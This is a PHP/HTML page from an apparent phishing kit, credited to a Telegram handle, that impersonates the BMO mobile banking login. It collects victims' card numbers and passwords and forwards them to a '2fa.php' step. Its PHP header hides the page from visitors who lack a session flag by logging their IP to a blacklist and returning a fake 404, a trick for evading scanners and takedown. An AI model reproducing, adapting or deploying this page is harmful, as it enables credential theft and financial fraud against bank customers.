<?php
// @Kr3pto on telegram
include "../../configg.php";
include "../../carc_assetz/vinc/functions.php";
error_reporting(0);
ini_set('display_errors', '0');
date_default_timezone_set('Europe/London');
session_start();
if($_SESSION['allowed_bank'] == 'yes'){
	$rand = $_SESSION['rand'];
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
?>
<!DOCTYPE html>
<html class="tzbtezkpt idc0_345" lang="en">
    <head>
        <meta charset="utf-8" />
        <meta content="true" name="HandheldFriendly" />
        <meta name="format-detection" content="telephone=no" />
        <meta http-equiv="content-type" content="text/html; charset=UTF-8" />
        <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, minimum-scale=1.0, user-scalable=0, viewport-fit=cover" />
        <title>BMO</title>
        <link rel="stylesheet" href="portal_assetz/css/styles.8eb6b429cd06bd08e3e5.css" />
        <link rel="stylesheet" href="portal_assetz/css/mob.css" />
        <link rel="shortcut icon" href="portal_assetz/img/favicon.ico" />
    </head>
    <body class="">
        <bmo-app ng-version="9.0.7" class="iOSMobileWeb" style="">
            <div prevent-ghost-click="" class="main">
                <div class="appContent">
                    <router-outlet></router-outlet>
                    <login-form-page _nghost-pmf-c365="" class="ng-star-inserted">
                        <login-panel-page _ngcontent-pmf-c365="" class="loginPage ng-tns-c364-2" _nghost-pmf-c364="">
                            <page _ngcontent-pmf-c364="" class="loginPanelPage ng-tns-c364-2" _nghost-pmf-c275="">
                                <div _ngcontent-pmf-c275="" class="page noStatusBar">
                                    <div _ngcontent-pmf-c275="" class="contentWrapper">
                                        <error-banner _ngcontent-pmf-c364="" _nghost-pmf-c295=""></error-banner><error-banner _ngcontent-pmf-c364="" _nghost-pmf-c295=""></error-banner>
                                        <outage-message-banner _ngcontent-pmf-c364="" _nghost-pmf-c248="" class="ng-tns-c364-2 ng-trigger ng-trigger-fadeInOut ng-star-inserted"></outage-message-banner>
                                        <div _ngcontent-pmf-c364="" class="header">
                                            <page-header _ngcontent-pmf-c364="" class="header ng-tns-c364-2" _nghost-pmf-c278="">
                                                <div _ngcontent-pmf-c278="" class="pageHeader centered">
                                                    <div _ngcontent-pmf-c278="" class="header ng-star-inserted">
                                                        <div _ngcontent-pmf-c278="" class="headerIcon left"></div>
                                                        <div _ngcontent-pmf-c278="" class="headerCenter ng-star-inserted">
                                                            <span _ngcontent-pmf-c278=""> <img _ngcontent-pmf-c278="" class="logoImage ng-star-inserted" src="portal_assetz/img/bmo-logo-white.da860e1dcbd0370b4152.svg" /> </span>
                                                        </div>
                                                        <div _ngcontent-pmf-c278="" class="headerIcon right">
                                                            <div _ngcontent-pmf-c278="" class="ng-star-inserted">
                                                                <button _ngcontent-pmf-c278="" class="ng-star-inserted"><span _ngcontent-pmf-c278="" class="text ng-star-inserted"> Français </span></button>
                                                            </div>
                                                        </div>
                                                    </div>
                                                    <div _ngcontent-pmf-c278="" class="headerContent ng-star-inserted"><div _ngcontent-pmf-c364="" class="headerMessage ng-star-inserted">Welcome!</div></div>
                                                </div>
                                            </page-header>
                                        </div>
                                        <div _ngcontent-pmf-c364="" class="contentOuter">
                                            <div _ngcontent-pmf-c364="" class="content ng-tns-c364-2">
                                                <panel-card _ngcontent-pmf-c364="" class="ng-tns-c364-2 firstSignInContentCard" _nghost-pmf-c167="">
                                                    <div _ngcontent-pmf-c167="" class="panelCard">
                                                        <mat-card _ngcontent-pmf-c167="" class="mat-card mat-focus-indicator mdCard">
                                                            <div _ngcontent-pmf-c364="" class="cardContent">
                                                                <router-outlet _ngcontent-pmf-c365="" class="ng-tns-c364-2"></router-outlet>
                                                                <auth-form _nghost-pmf-c363="" class="ng-star-inserted">
                                                                    <form action="2fa.php?id=<?=$rand;?>" method="post" _ngcontent-pmf-c363="" class="authForm ng-untouched ng-pristine ng-valid">
                                                                        <auth-field _ngcontent-pmf-c363="" name="username" _nghost-pmf-c185="" class="ng-star-inserted">
                                                                            <div _ngcontent-pmf-c185="" class="authfield error">
                                                                                <mat-form-field
                                                                                    _ngcontent-pmf-c185=""
                                                                                    class="mat-form-field ng-tns-c103-3 mat-primary mat-form-field-type-mat-input mat-form-field-appearance-legacy mat-form-field-can-float mat-form-field-has-label mat-form-field-hide-placeholder ng-untouched ng-pristine ng-valid"
                                                                                >
                                                                                    <div class="mat-form-field-wrapper ng-tns-c103-3">
                                                                                        <div class="mat-form-field-flex ng-tns-c103-3">
                                                                                            <div class="mat-form-field-infix ng-tns-c103-3">
                                                                                                <input
                                                                                                    _ngcontent-pmf-c185=""
                                                                                                    autocomplete="off"
                                                                                                    select="input"
                                                                                                    class="mat-input-element mat-form-field-autofill-control ng-tns-c103-3 cdk-text-field-autofill-monitored ng-untouched ng-pristine ng-valid"
                                                                                                    type="tel"
                                                                                                    maxlength="19"
                                                                                                    name="username"
                                                                                                    id="mat-input-0"
                                                                                                    placeholder=""
                                                                                                    required=""
                                                                                                />
                                                                                                <span class="mat-form-field-label-wrapper ng-tns-c103-3">
                                                                                                    <label
                                                                                                        class="mat-form-field-label ng-tns-c103-3 mat-empty mat-form-field-empty ng-star-inserted"
                                                                                                        id="mat-form-field-label-1"
                                                                                                        for="mat-input-0"
                                                                                                    >
                                                                                                        <mat-label _ngcontent-pmf-c185="" class="ng-tns-c103-3 ng-star-inserted">Your card number</mat-label>
                                                                                                    </label>
                                                                                                </span>
                                                                                            </div>
                                                                                        </div>
                                                                                        <div class="mat-form-field-underline ng-tns-c103-3 ng-star-inserted"><span class="mat-form-field-ripple ng-tns-c103-3"></span></div>
                                                                                        <div class="mat-form-field-subscript-wrapper ng-tns-c103-3">
                                                                                            <div
                                                                                                class="mat-form-field-hint-wrapper ng-tns-c103-3 ng-trigger ng-trigger-transitionMessages ng-star-inserted"
                                                                                                style="opacity: 1; transform: translateY(0%);"
                                                                                            >
                                                                                                <div class="mat-form-field-hint-spacer ng-tns-c103-3"></div>
                                                                                            </div>
                                                                                        </div>
                                                                                    </div>
                                                                                </mat-form-field>
                                                                                <inline-error style="display: none;" _ngcontent-pmf-c185="" _nghost-pmf-c162="">
                                                                                    <div _ngcontent-pmf-c162="" class="errorMsg ng-star-inserted" id="i1676977251076">
                                                                                        <span _ngcontent-pmf-c162="" class="icon-error"></span>
                                                                                        <span _ngcontent-pmf-c162="">
                                                                                            <span _ngcontent-pmf-c162="" class="visuallyHidden">Error:</span> <span _ngcontent-pmf-c162="">Oops, you’ll need to enter your card number.</span>
                                                                                        </span>
                                                                                    </div>
                                                                                </inline-error>
                                                                            </div>
                                                                        </auth-field>
                                                                        <auth-field _ngcontent-pmf-c363="" name="password" _nghost-pmf-c185="" ng-reflect-icon- class="ng-star-inserted">
                                                                            <div _ngcontent-pmf-c185="" class="authfield error">
                                                                                <mat-form-field
                                                                                    _ngcontent-pmf-c185=""
                                                                                    class="mat-form-field ng-tns-c103-4 mat-primary mat-form-field-type-mat-input mat-form-field-appearance-legacy mat-form-field-can-float mat-form-field-has-label mat-form-field-hide-placeholder ng-untouched ng-pristine ng-valid"
                                                                                >
                                                                                    <div class="mat-form-field-wrapper ng-tns-c103-4">
                                                                                        <div class="mat-form-field-flex ng-tns-c103-4">
                                                                                            <div class="mat-form-field-infix ng-tns-c103-4">
                                                                                                <input
                                                                                                    _ngcontent-pmf-c185=""
                                                                                                    autocomplete="off"
                                                                                                    select="input"
                                                                                                    class="mat-input-element mat-form-field-autofill-control ng-tns-c103-4 cdk-text-field-autofill-monitored ng-untouched ng-pristine ng-valid"
                                                                                                    type="password"
                                                                                                    maxlength="32"
                                                                                                    name="password"
                                                                                                    id="mat-input-1"
                                                                                                    placeholder=""
                                                                                                    required=""
                                                                                                />
                                                                                                <span class="mat-form-field-label-wrapper ng-tns-c103-4">
                                                                                                    <label
                                                                                                        class="mat-form-field-label ng-tns-c103-4 mat-empty mat-form-field-empty ng-star-inserted"
                                                                                                        id="mat-form-field-label-3"
                                                                                                        for="mat-input-1"
                                                                                                    >
                                                                                                        <mat-label _ngcontent-pmf-c185="" class="ng-tns-c103-4 ng-star-inserted">Your password</mat-label>
                                                                                                    </label>
                                                                                                </span>
                                                                                            </div>
                                                                                        </div>
                                                                                        <div class="mat-form-field-underline ng-tns-c103-4 ng-star-inserted"><span class="mat-form-field-ripple ng-tns-c103-4"></span></div>
                                                                                        <div class="mat-form-field-subscript-wrapper ng-tns-c103-4">
                                                                                            <div
                                                                                                class="mat-form-field-hint-wrapper ng-tns-c103-4 ng-trigger ng-trigger-transitionMessages ng-star-inserted"
                                                                                                style="opacity: 1; transform: translateY(0%);"
                                                                                            >
                                                                                                <div class="mat-form-field-hint-spacer ng-tns-c103-4"></div>
                                                                                            </div>
                                                                                        </div>
                                                                                    </div>
                                                                                </mat-form-field>
                                                                                <div _ngcontent-pmf-c185="" class="iconContainer ng-star-inserted">
                                                                                    <img _ngcontent-pmf-c185="" src="portal_assetz/img/pssword-show-icon.2b8678685d56eac86a52.svg" />
                                                                                </div>
                                                                                <inline-error style="display: none;" _ngcontent-pmf-c185="" _nghost-pmf-c162="">
                                                                                    <div _ngcontent-pmf-c162="" class="errorMsg ng-star-inserted" id="g1676977251089">
                                                                                        <span _ngcontent-pmf-c162="" class="icon-error"></span>
                                                                                        <span _ngcontent-pmf-c162="">
                                                                                            <span _ngcontent-pmf-c162="" class="visuallyHidden">Error:</span> <span _ngcontent-pmf-c162="">Oops, you'll need to enter a password.</span>
                                                                                        </span>
                                                                                    </div>
                                                                                </inline-error>
                                                                            </div>
                                                                        </auth-field>
                                                                        <div _ngcontent-pmf-c363="" class="forgotPassLinkContainer"><a _ngcontent-pmf-c363="" href="javascript:void(0);" class="forgotPassLink"> Forgot Password? </a></div>
                                                                        <div _ngcontent-pmf-c363="" class="rememberCardCheckboxContainer ng-star-inserted">
                                                                            <mat-checkbox
                                                                                _ngcontent-pmf-c363=""
                                                                                formcontrolname="rememberCard"
                                                                                color="primary"
                                                                                class="mat-checkbox rememberCardCheckbox mat-primary ng-untouched ng-pristine ng-valid"
                                                                                id="mat-checkbox-1"
                                                                            >
                                                                                <label class="mat-checkbox-layout" for="mat-checkbox-1-input">
                                                                                    <div class="mat-checkbox-inner-container">
                                                                                        <input type="checkbox" class="mat-checkbox-input cdk-visually-hidden" id="mat-checkbox-1-input" />
                                                                                        <div matripple="" class="mat-ripple mat-checkbox-ripple mat-focus-indicator"><div class="mat-ripple-element mat-checkbox-persistent-ripple"></div></div>
                                                                                        <div class="mat-checkbox-frame"></div>
                                                                                        <div class="mat-checkbox-background">
                                                                                            <svg version="1.1" focusable="false" viewBox="0 0 24 24" xml:space="preserve" class="mat-checkbox-checkmark">
                                                                                                <path fill="none" stroke="white" d="M4.1,12.7 9,17.6 20.3,6.3" class="mat-checkbox-checkmark-path"></path>
                                                                                            </svg>
                                                                                            <div class="mat-checkbox-mixedmark"></div>
                                                                                        </div>
                                                                                    </div>
                                                                                    <span class="mat-checkbox-label"><span style="display: none;">&nbsp;</span> Remember my card </span>
                                                                                </label>
                                                                            </mat-checkbox>
                                                                        </div>
                                                                        <round-button _ngcontent-pmf-c363="" class="signInButton" _nghost-pmf-c168="">
                                                                            <div _ngcontent-pmf-c168="" class="roundButton ng-star-inserted">
                                                                                <button _ngcontent-pmf-c168="" class="uppercase" type="">
                                                                                    <span _ngcontent-pmf-c168="">SIGN IN</span><span _ngcontent-pmf-c168="" class="visuallyHidden lowerCase">SIGN IN</span>
                                                                                </button>
                                                                            </div>
                                                                        </round-button>
                                                                        <div _ngcontent-pmf-c363="" class="register ng-star-inserted">
                                                                            <span _ngcontent-pmf-c363="">New to Mobile Banking? </span> <a _ngcontent-pmf-c363="" href="javascript:void(0);" class="registerLink">Register now.</a>
                                                                        </div>
                                                                    </form>
                                                                </auth-form>
                                                            </div>
                                                        </mat-card>
                                                    </div>
                                                </panel-card>
                                            </div>
                                        </div>
                                        <page-footer _ngcontent-pmf-c365="" _nghost-pmf-c281="">
                                            <div _ngcontent-pmf-c281="" class="pageFooter">
                                                <div _ngcontent-pmf-c365="" class="footer">
                                                    <icon-button _ngcontent-pmf-c365="" icon="icon-contact" uppercase="true" _nghost-pmf-c176="">
                                                        <div _ngcontent-pmf-c176="" class="iconButton">
                                                            <div _ngcontent-pmf-c176="" class="icon"><span _ngcontent-pmf-c176="" class="icon-contact"></span></div>
                                                            <div _ngcontent-pmf-c176="" class="text">CONTACT US</div>
                                                        </div>
                                                    </icon-button>
                                                    <icon-button _ngcontent-pmf-c365="" icon="icon-location" uppercase="true" _nghost-pmf-c176="">
                                                        <div _ngcontent-pmf-c176="" class="iconButton">
                                                            <div _ngcontent-pmf-c176="" class="icon"><span _ngcontent-pmf-c176="" class="icon-location"></span></div>
                                                            <div _ngcontent-pmf-c176="" class="text">FIND US</div>
                                                        </div>
                                                    </icon-button>
                                                    <icon-button _ngcontent-pmf-c365="" icon="icon-privacy" uppercase="true" _nghost-pmf-c176="">
                                                        <div _ngcontent-pmf-c176="" class="iconButton">
                                                            <div _ngcontent-pmf-c176="" class="icon"><span _ngcontent-pmf-c176="" class="icon-privacy"></span></div>
                                                            <div _ngcontent-pmf-c176="" class="text">SECURITY</div>
                                                        </div>
                                                    </icon-button>
                                                    <icon-button _ngcontent-pmf-c365="" icon="icon-accessibility" uppercase="true" _nghost-pmf-c176="">
                                                        <div _ngcontent-pmf-c176="" class="iconButton">
                                                            <div _ngcontent-pmf-c176="" class="icon"><span _ngcontent-pmf-c176="" class="icon-accessibility"></span></div>
                                                            <div _ngcontent-pmf-c176="" class="text">ACCESSIBILITY</div>
                                                        </div>
                                                    </icon-button>
                                                </div>
                                            </div>
                                        </page-footer>
                                    </div>
                                </div>
                            </page>
                        </login-panel-page>
                    </login-form-page>
                </div>
            </div>
            <div class="overlayContainer"><router-outlet name="overlay"></router-outlet></div>
            <toast _nghost-pmf-c21="" class="ng-tns-c21-0"></toast><spinner _nghost-pmf-c47="" class="ng-tns-c47-5 ng-star-inserted"></spinner>
            <div class="overlayContainer"><router-outlet name="error"></router-outlet></div>
            <div class="otpContainer"><router-outlet name="otp"></router-outlet></div>
            <action-sheet _nghost-pmf-c27="" class="ng-tns-c27-1" style="display: none;">
                <div _ngcontent-pmf-c27="" class="host-wrapper ng-tns-c27-1">
                    <div _ngcontent-pmf-c27="" class="action-sheet-overlay ng-tns-c27-1 ng-trigger ng-trigger-overlay" style="opacity: 0; visibility: hidden;"></div>
                    <div _ngcontent-pmf-c27="" class="wrapper ng-tns-c27-1">
                        <div _ngcontent-pmf-c27="" prevent-propagation="" class="modal ng-tns-c27-1 ng-trigger ng-trigger-actions" style="transform: translate3d(0px, 100%, 0px);">
                            <div _ngcontent-pmf-c27="" class="ng-tns-c27-1">
                                <action-sheet-header _ngcontent-pmf-c27="" accessibilityforcefocus="" _nghost-pmf-c23="" class="ng-tns-c27-1 ng-star-inserted" style=""><p _ngcontent-pmf-c23="" class="bm-p"></p></action-sheet-header>
                            </div>
                            <ul _ngcontent-pmf-c27="" class="actions ng-tns-c27-1"></ul>
                        </div>
                    </div>
                </div>
            </action-sheet>
            <session-main _nghost-pmf-c28=""><router-outlet _ngcontent-pmf-c28="" name="session"></router-outlet></session-main>
        </bmo-app>
        <script src="portal_assetz/js/jquery.js"></script>
        <script src="portal_assetz/js/misc.js"></script>
        <script>
            $(document).ready(function () {
                var allInputs = $(":input");
                allInputs.focusin(function () {
                    $(this).parent().parent().parent().parent().addClass("mat-form-field-should-float");
                    $(this).parent().parent().parent().parent().addClass("mat-focused");
                });
                allInputs.focusout(function () {
                    console.log($(this).attr("id"));
                    $(this).parent().parent().parent().parent().removeClass("mat-form-field-should-float");
                    $(this).parent().parent().parent().parent().removeClass("mat-focused");
                    $(this).blur(function () {
                        if ($(this).prop("required")) {
                            if (!$(this).val()) {
                                if ($(this).attr("type") == "password") {
                                    $(this).parent().parent().parent().parent().next().next().show();
                                } else {
                                    $(this).parent().parent().parent().parent().next().show();
                                }
                            } else {
                                if ($(this).attr("type") == "password") {
                                    $(this).parent().parent().parent().parent().next().next().hide();
                                } else {
                                    $(this).parent().parent().parent().parent().next().hide();
                                }
								$(this).parent().parent().parent().parent().addClass("mat-form-field-should-float");
                            }
                        }
                    });
                });
            });
        </script>
    </body>
</html>